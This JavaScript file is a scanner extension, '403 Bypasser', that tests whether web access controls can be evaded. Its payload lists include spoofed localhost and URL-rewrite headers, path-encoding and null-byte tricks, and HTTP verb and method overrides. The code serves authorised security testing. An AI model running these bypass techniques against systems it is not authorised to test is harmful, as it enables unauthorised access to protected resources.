// 403 Bypasser — Active access control bypass testing
// Passive: Detects 403/401 responses and suggests bypass techniques.
// Active: Tries all bypass techniques and reports which ones succeed.

registerExtenderCallbacks({
    extensionName: "403 Bypasser",
    extensionDescription: "Actively tests access control bypass techniques for 403/401 responses: header injection, path manipulation, method override",
    extensionVersion: "2.0.0",
    extensionAuthor: "Pry"
});

var seenPaths = {};

function getHeader(headers, name) {
    if (!headers) return null;
    var keys = Object.keys(headers);
    var lower = name.toLowerCase();
    for (var i = 0; i < keys.length; i++) {
        if (keys[i].toLowerCase() === lower) {
            return headers[keys[i]];
        }
    }
    return null;
}

function getHost(url) {
    var match = /^https?:\/\/([^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

function getPath(url) {
    var match = /^https?:\/\/[^\/]+(\/[^?#]*)/i.exec(url);
    return match ? match[1] : "/";
}

function getBaseUrl(url) {
    var match = /^(https?:\/\/[^\/\?#]+)/i.exec(url);
    return match ? match[1] : "";
}

// ========== PASSIVE DETECTION ==========

callbacks.addScannerCheck({
    passiveAuditRequest: function(req, resp) {
        if (!req || !req.url) return [];
        if (!resp) return [];

        // Only trigger on 403 Forbidden or 401 Unauthorized
        if (resp.status !== 403 && resp.status !== 401) return [];

        var url = req.url;
        var host = getHost(url);
        var path = getPath(url);

        var pathKey = host + ":" + path;
        if (seenPaths[pathKey]) return [];
        seenPaths[pathKey] = true;

        var keys = Object.keys(seenPaths);
        if (keys.length > 500) {
            var removeCount = keys.length - 400;
            for (var r = 0; r < removeCount; r++) {
                delete seenPaths[keys[r]];
            }
        }

        callbacks.printOutput("[403 Bypasser] Detected HTTP " + resp.status + " at " + path + " — use 'Test 403 Bypass Techniques' to try bypasses");

        return [{
            name: "403/401 Response Detected at " + path,
            detail: "The URL " + url + " returned HTTP " + resp.status + ". Use the 'Test 403 Bypass Techniques' context menu action to actively test bypass methods.",
            severity: "info",
            confidence: "certain",
            remediation: "Run active bypass testing to determine if access controls can be circumvented.",
            url: url
        }];
    }
});

// ========== ACTIVE CONTEXT MENU HANDLERS ==========

callbacks.addContextMenuItem("Test 403 Bypass Techniques", "test-403-bypass");
callbacks.registerContextMenuHandler("test-403-bypass", function(targetURL, requestData) {
    callbacks.printOutput("\n[403 Bypasser] === Testing 403 Bypass Techniques on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";
    var baseUrl = getBaseUrl(targetURL);
    var path = getPath(targetURL);
    var cleanPath = path.replace(/\/$/, "");
    var findings = [];
    var bypassed = [];

    // Get baseline (should be 403/401)
    callbacks.printOutput("[403 Bypasser] Fetching baseline for " + targetURL + "...");
    var baseline = helpers.makeHttpRequest(method, targetURL, originalHeaders, body);
    if (!baseline) {
        callbacks.printOutput("[403 Bypasser] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[403 Bypasser] Baseline: HTTP " + baseline.status);

    // Helper to test a bypass and report
    function testBypass(testMethod, testUrl, testHeaders, testBody, technique, category) {
        var resp = helpers.makeHttpRequest(testMethod, testUrl, testHeaders, testBody);
        if (!resp) return;

        if (resp.status >= 200 && resp.status < 400 && resp.status !== baseline.status) {
            var bodyLen = resp.body ? resp.body.length : 0;
            if (bodyLen < 20) return; // Skip tiny redirect-like responses

            callbacks.printOutput("[403 Bypasser] BYPASS FOUND (" + category + "): " + technique + " => HTTP " + resp.status + " (" + bodyLen + " bytes)");
            bypassed.push({ technique: technique, category: category, status: resp.status, size: bodyLen });
        }
    }

    // === 1. Header-based bypasses ===
    callbacks.printOutput("[403 Bypasser] Testing header-based bypasses...");
    var headerBypasses = [
        { header: "X-Forwarded-For", value: "127.0.0.1" },
        { header: "X-Forwarded-For", value: "::1" },
        { header: "X-Original-URL", value: path },
        { header: "X-Rewrite-URL", value: path },
        { header: "X-Custom-IP-Authorization", value: "127.0.0.1" },
        { header: "X-Originating-IP", value: "127.0.0.1" },
        { header: "X-Remote-IP", value: "127.0.0.1" },
        { header: "X-Client-IP", value: "127.0.0.1" },
        { header: "X-Real-IP", value: "127.0.0.1" },
        { header: "X-Host", value: "127.0.0.1" },
        { header: "X-Forwarded-Host", value: "127.0.0.1" },
        { header: "Referer", value: baseUrl + "/" }
    ];

    for (var h = 0; h < headerBypasses.length; h++) {
        var hb = headerBypasses[h];
        var testHeaders = {};
        var oKeys = Object.keys(originalHeaders);
        for (var k = 0; k < oKeys.length; k++) {
            testHeaders[oKeys[k]] = originalHeaders[oKeys[k]];
        }
        testHeaders[hb.header] = hb.value;
        testBypass(method, targetURL, testHeaders, body, hb.header + ": " + hb.value, "Header Injection");
    }

    // X-Original-URL with root path (common IIS/Spring bypass)
    var rootHeaders = {};
    var rKeys = Object.keys(originalHeaders);
    for (var rk = 0; rk < rKeys.length; rk++) {
        rootHeaders[rKeys[rk]] = originalHeaders[rKeys[rk]];
    }
    rootHeaders["X-Original-URL"] = path;
    testBypass(method, baseUrl + "/", rootHeaders, body, "X-Original-URL: " + path + " (request to /)", "Header Injection");

    // === 2. Path manipulation bypasses ===
    callbacks.printOutput("[403 Bypasser] Testing path manipulation bypasses...");
    var pathVariants = [
        { path: cleanPath + "/.", desc: "Trailing dot" },
        { path: cleanPath + "/./", desc: "Dot-segment /path/./" },
        { path: cleanPath + "%2f", desc: "URL-encoded trailing slash" },
        { path: cleanPath + "%2f/", desc: "Double slash via encoding" },
        { path: "/" + cleanPath.substring(1), desc: "Double leading slash" },
        { path: cleanPath + ";", desc: "Trailing semicolon" },
        { path: cleanPath + "%09", desc: "URL-encoded tab" },
        { path: cleanPath + "%20", desc: "URL-encoded space" },
        { path: cleanPath + "%00", desc: "Null byte" },
        { path: "/.;" + cleanPath, desc: "/.;/path bypass" },
        { path: cleanPath + "..;/", desc: "path..;/ traversal" },
        { path: cleanPath + "?", desc: "Trailing question mark" },
        { path: cleanPath + "#", desc: "Trailing hash" },
        { path: cleanPath + "//", desc: "Trailing double slash" },
        { path: cleanPath.toUpperCase(), desc: "UPPERCASE path" },
        { path: cleanPath + ".json", desc: ".json extension" },
        { path: cleanPath + ".html", desc: ".html extension" },
        { path: cleanPath + "/~", desc: "Tilde appended" },
        { path: cleanPath + "..%00/", desc: "Null byte in traversal" },
        { path: cleanPath + "..%0d/", desc: "CR in traversal" },
        { path: cleanPath + "%23", desc: "Encoded hash" },
        { path: cleanPath.replace(/\/([^\/]+)$/, "/%2e/$1"), desc: "Encoded dot in parent" }
    ];

    for (var p = 0; p < pathVariants.length; p++) {
        var pv = pathVariants[p];
        var testUrl = baseUrl + pv.path;
        testBypass(method, testUrl, originalHeaders, body, testUrl + " (" + pv.desc + ")", "Path Manipulation");
    }

    // === 3. HTTP method override ===
    callbacks.printOutput("[403 Bypasser] Testing HTTP method overrides...");
    var methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD", "TRACE"];
    for (var m = 0; m < methods.length; m++) {
        if (methods[m] === method) continue;
        testBypass(methods[m], targetURL, originalHeaders, body, methods[m] + " " + targetURL, "Method Override");
    }

    // Method override via headers
    var overrideHeaders = [
        { header: "X-HTTP-Method-Override", value: "GET" },
        { header: "X-HTTP-Method", value: "GET" },
        { header: "X-Method-Override", value: "GET" },
        { header: "X-HTTP-Method-Override", value: "POST" }
    ];
    for (var mo = 0; mo < overrideHeaders.length; mo++) {
        var moh = overrideHeaders[mo];
        var moHeaders = {};
        var moKeys = Object.keys(originalHeaders);
        for (var mk = 0; mk < moKeys.length; mk++) {
            moHeaders[moKeys[mk]] = originalHeaders[moKeys[mk]];
        }
        moHeaders[moh.header] = moh.value;
        testBypass("POST", targetURL, moHeaders, body, "POST + " + moh.header + ": " + moh.value, "Method Override");
    }

    // === Report findings ===
    if (bypassed.length > 0) {
        var bypassSummary = [];
        for (var b = 0; b < bypassed.length; b++) {
            bypassSummary.push("  [" + bypassed[b].category + "] " + bypassed[b].technique + " => HTTP " + bypassed[b].status + " (" + bypassed[b].size + " bytes)");
        }
        var detail = "The URL " + targetURL + " returned HTTP " + baseline.status + " but " + bypassed.length +
            " bypass technique(s) returned a different (success) status:\n\n" + bypassSummary.join("\n");

        helpers.reportFinding(
            "403 Bypass: " + bypassed.length + " Technique(s) Succeeded at " + path,
            "high",
            detail,
            targetURL
        );
        findings.push({ name: "403 bypass found", severity: "high", url: targetURL });

        callbacks.printOutput("[403 Bypasser] RESULTS: " + bypassed.length + " bypass(es) found:");
        for (var br = 0; br < bypassSummary.length; br++) {
            callbacks.printOutput(bypassSummary[br]);
        }
    } else {
        callbacks.printOutput("[403 Bypasser] No bypasses found. Access controls appear solid for " + path);
    }

    callbacks.printOutput("[403 Bypasser] === 403 bypass test complete: " + bypassed.length + " bypass(es) ===\n");
    return findings.length > 0 ? findings : null;
});

// ========== ADVANCED BYPASS TECHNIQUES ==========

callbacks.addContextMenuItem("Advanced 403 Bypasses", "advanced-403-bypass");
callbacks.registerContextMenuHandler("advanced-403-bypass", function(targetURL, requestData) {
    callbacks.printOutput("\n[403 Bypasser] === Advanced 403 Bypass Techniques on " + targetURL + " ===");

    var method = (requestData && requestData.method) ? requestData.method : "GET";
    var originalHeaders = (requestData && requestData.headers) ? requestData.headers : {};
    var body = (requestData && requestData.body) ? requestData.body : "";
    var baseUrl = getBaseUrl(targetURL);
    var path = getPath(targetURL);
    var cleanPath = path.replace(/\/$/, "");
    var bypassed = [];

    // Get baseline
    var baseline = helpers.makeHttpRequest(method, targetURL, originalHeaders, body);
    if (!baseline) {
        callbacks.printOutput("[403 Bypasser] ERROR: Could not reach target.");
        return null;
    }
    callbacks.printOutput("[403 Bypasser] Baseline: HTTP " + baseline.status);

    function testAdvanced(testMethod, testUrl, testHeaders, testBody, technique, category) {
        var resp = helpers.makeHttpRequest(testMethod, testUrl, testHeaders, testBody);
        if (!resp) return;
        if (resp.status >= 200 && resp.status < 400 && resp.status !== baseline.status) {
            var bodyLen = resp.body ? resp.body.length : 0;
            if (bodyLen < 20) return;
            callbacks.printOutput("[403 Bypasser] BYPASS FOUND (" + category + "): " + technique + " => HTTP " + resp.status + " (" + bodyLen + " bytes)");
            bypassed.push({ technique: technique, category: category, status: resp.status, size: bodyLen });
        }
    }

    function copyHeaders(src) {
        var dst = {};
        var ks = Object.keys(src);
        for (var i = 0; i < ks.length; i++) {
            dst[ks[i]] = src[ks[i]];
        }
        return dst;
    }

    // --- 1. Case variation bypass ---
    callbacks.printOutput("[403 Bypasser] Testing case variation bypasses...");
    var pathSegments = cleanPath.split("/");
    var lastSegment = pathSegments[pathSegments.length - 1] || "";

    if (lastSegment.length > 0) {
        var caseVariations = [];
        // Capitalize first letter
        caseVariations.push(lastSegment.charAt(0).toUpperCase() + lastSegment.substring(1));
        // ALL UPPERCASE
        caseVariations.push(lastSegment.toUpperCase());
        // aLtErNaTiNg case
        var altCase = "";
        for (var ci = 0; ci < lastSegment.length; ci++) {
            if (ci % 2 === 0) {
                altCase += lastSegment.charAt(ci).toLowerCase();
            } else {
                altCase += lastSegment.charAt(ci).toUpperCase();
            }
        }
        caseVariations.push(altCase);
        // all lowercase (if original has uppercase)
        caseVariations.push(lastSegment.toLowerCase());

        var pathPrefix = pathSegments.slice(0, pathSegments.length - 1).join("/");
        for (var cv = 0; cv < caseVariations.length; cv++) {
            var casePath = pathPrefix + "/" + caseVariations[cv];
            testAdvanced(method, baseUrl + casePath, originalHeaders, body, baseUrl + casePath + " (" + caseVariations[cv] + ")", "Case Variation");
        }
    }

    // --- 2. Unicode normalization bypass ---
    callbacks.printOutput("[403 Bypasser] Testing Unicode normalization bypasses...");
    var unicodeVariants = [
        { path: cleanPath.replace(/\//g, "/%c0%ae/"), desc: "Overlong dot encoding %c0%ae" },
        { path: cleanPath.replace(/\//g, "/%e0%80%ae/"), desc: "3-byte overlong dot %e0%80%ae" },
        { path: cleanPath.replace(/\//g, "/%c0%af/"), desc: "Overlong slash %c0%af" },
        { path: cleanPath + "/%c0%ae%c0%ae/", desc: "Overlong dot-dot traversal" },
        { path: cleanPath.replace(/a/g, "%c0%e1"), desc: "Overlong 'a' encoding" }
    ];

    for (var ui = 0; ui < unicodeVariants.length; ui++) {
        testAdvanced(method, baseUrl + unicodeVariants[ui].path, originalHeaders, body, baseUrl + unicodeVariants[ui].path + " (" + unicodeVariants[ui].desc + ")", "Unicode Normalization");
    }

    // --- 3. Null byte injection ---
    callbacks.printOutput("[403 Bypasser] Testing null byte injection...");
    var nullVariants = [
        { path: cleanPath + "%00", desc: "Trailing null byte" },
        { path: cleanPath + "%00.html", desc: "Null byte + .html extension" },
        { path: cleanPath + "%00.json", desc: "Null byte + .json extension" },
        { path: cleanPath + "%00/", desc: "Null byte + trailing slash" },
        { path: cleanPath + "%00index.html", desc: "Null byte + index.html" }
    ];

    for (var ni = 0; ni < nullVariants.length; ni++) {
        testAdvanced(method, baseUrl + nullVariants[ni].path, originalHeaders, body, baseUrl + nullVariants[ni].path + " (" + nullVariants[ni].desc + ")", "Null Byte Injection");
    }

    // --- 4. Path parameter / semicolon bypass ---
    callbacks.printOutput("[403 Bypasser] Testing path parameter bypasses...");
    var pathParamVariants = [
        { path: ".;" + cleanPath, desc: ".;/path (Tomcat)" },
        { path: cleanPath + ";foo=bar", desc: "path;param=value" },
        { path: cleanPath + ";/", desc: "path;/" },
        { path: cleanPath + ";.css", desc: "path;.css (static file bypass)" },
        { path: cleanPath + ";.js", desc: "path;.js" },
        { path: cleanPath + ";.png", desc: "path;.png" }
    ];

    for (var pi = 0; pi < pathParamVariants.length; pi++) {
        testAdvanced(method, baseUrl + pathParamVariants[pi].path, originalHeaders, body, baseUrl + pathParamVariants[pi].path + " (" + pathParamVariants[pi].desc + ")", "Path Parameter");
    }

    // --- 5. Double URL encoding ---
    callbacks.printOutput("[403 Bypasser] Testing double URL encoding...");
    var doubleEncoded = cleanPath.replace(/\//g, "%252f");
    testAdvanced(method, baseUrl + "/" + doubleEncoded, originalHeaders, body, baseUrl + "/" + doubleEncoded + " (double encoded slashes)", "Double URL Encoding");
    // Also double-encode dots
    var doubleEncodedDots = cleanPath.replace(/\./g, "%252e");
    testAdvanced(method, baseUrl + doubleEncodedDots, originalHeaders, body, baseUrl + doubleEncodedDots + " (double encoded dots)", "Double URL Encoding");
    // Double encode the whole path
    var fullDoubleEncoded = "";
    for (var de = 0; de < cleanPath.length; de++) {
        var ch = cleanPath.charAt(de);
        if (ch === "/") {
            fullDoubleEncoded += "%252f";
        } else {
            fullDoubleEncoded += ch;
        }
    }
    testAdvanced(method, baseUrl + "/" + fullDoubleEncoded, originalHeaders, body, baseUrl + "/" + fullDoubleEncoded + " (full double encode)", "Double URL Encoding");

    // --- 6. _method query param override ---
    callbacks.printOutput("[403 Bypasser] Testing _method query param override...");
    var methodOverrideMethods = ["GET", "POST", "PUT", "PATCH", "DELETE"];
    for (var mi = 0; mi < methodOverrideMethods.length; mi++) {
        var overrideMethod = methodOverrideMethods[mi];
        if (overrideMethod === method) continue;
        var overrideUrl = targetURL + (targetURL.indexOf("?") !== -1 ? "&" : "?") + "_method=" + overrideMethod;
        testAdvanced("POST", overrideUrl, originalHeaders, body, "POST " + overrideUrl + " (_method=" + overrideMethod + ")", "Method Query Param");
    }

    // --- 7. HTTP verb tampering ---
    callbacks.printOutput("[403 Bypasser] Testing HTTP verb tampering...");
    var verbTampering = ["OPTIONS", "TRACE", "PATCH", "PROPFIND", "MOVE", "COPY", "LOCK", "UNLOCK", "MKCOL"];
    for (var vi = 0; vi < verbTampering.length; vi++) {
        if (verbTampering[vi] === method) continue;
        testAdvanced(verbTampering[vi], targetURL, originalHeaders, body, verbTampering[vi] + " " + targetURL, "Verb Tampering");
    }

    // Also test with _method in body for POST
    var bodyOverrideHeaders = copyHeaders(originalHeaders);
    bodyOverrideHeaders["Content-Type"] = "application/x-www-form-urlencoded";
    var bodyMethods = ["GET", "PUT", "DELETE", "PATCH"];
    for (var bmi = 0; bmi < bodyMethods.length; bmi++) {
        testAdvanced("POST", targetURL, bodyOverrideHeaders, "_method=" + bodyMethods[bmi], "POST body _method=" + bodyMethods[bmi], "Verb Tampering");
    }

    // === Report findings ===
    if (bypassed.length > 0) {
        var summary = [];
        for (var b = 0; b < bypassed.length; b++) {
            summary.push("  [" + bypassed[b].category + "] " + bypassed[b].technique + " => HTTP " + bypassed[b].status + " (" + bypassed[b].size + " bytes)");
        }

        helpers.reportFinding(
            "Advanced 403 Bypass: " + bypassed.length + " Technique(s) Succeeded at " + path,
            "high",
            "Advanced bypass testing on " + targetURL + " (baseline: HTTP " + baseline.status + ") found " + bypassed.length + " bypass(es):\n\n" + summary.join("\n"),
            targetURL
        );

        callbacks.printOutput("[403 Bypasser] RESULTS: " + bypassed.length + " advanced bypass(es) found:");
        for (var sr = 0; sr < summary.length; sr++) {
            callbacks.printOutput(summary[sr]);
        }
    } else {
        callbacks.printOutput("[403 Bypasser] No advanced bypasses found for " + path);
    }

    callbacks.printOutput("[403 Bypasser] === Advanced bypass test complete: " + bypassed.length + " bypass(es) ===\n");
    return bypassed.length > 0 ? [{ name: "Advanced 403 bypass", severity: "high", url: targetURL }] : null;
});

callbacks.printOutput("[403 Bypasser] Extension loaded — passive 403 detection + active bypass testing (basic + advanced: case, unicode, null byte, path param, double encode, _method, verb tampering)");
